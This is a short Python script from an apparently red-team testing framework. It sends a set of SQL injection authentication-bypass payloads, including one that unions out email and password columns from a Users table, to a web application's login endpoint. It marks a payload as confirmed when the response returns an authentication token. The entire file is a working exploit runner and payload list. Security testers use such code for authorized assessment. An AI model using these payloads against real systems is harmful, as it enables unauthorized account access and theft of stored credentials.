from redteam.transport.client import TransportClient


# Each payload goes in the "email" field at /rest/user/login.
# A successful auth-bypass returns an authentication token despite the
# wrong password — that's the proof, not just a 200 status.
SQLI_PAYLOADS = {
    "classic_or_1=1": "' OR '1'='1",
    "classic_or_1=1_comment": "' OR 1=1--",
    "admin_comment_bypass": "admin'--",
    "union_select_null": "' UNION SELECT NULL--",
    "union_select_null_email_shape": "' UNION SELECT email,password,1,1,1,1,1,1,1,1,1,1,1,1 FROM Users--",
}


def verify_sqli_payload_matrix(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Tries several classic SQLi auth-bypass payload shapes against the login
    endpoint. A payload is only confirmed if the response actually contains
    an authentication token — never on status code alone, since a 401/500
    is the normal, safe response to a rejected payload.
    """
    client = TransportClient(run_id)
    results = {}

    for name, payload in SQLI_PAYLOADS.items():
        resp = client.request(
            "POST", f"{base_url}/rest/user/login",
            json={"email": payload, "password": "irrelevant"},
        )
        body = resp.text
        confirmed = resp.status_code == 200 and '"authentication"' in body
        results[name] = {
            "payload": payload,
            "status_code": resp.status_code,
            "confirmed": confirmed,
            "body_preview": body[:200],
        }

    client.close()

    any_confirmed = any(r["confirmed"] for r in results.values())
    return {
        "any_payload_confirmed": any_confirmed,
        "results": results,
    }
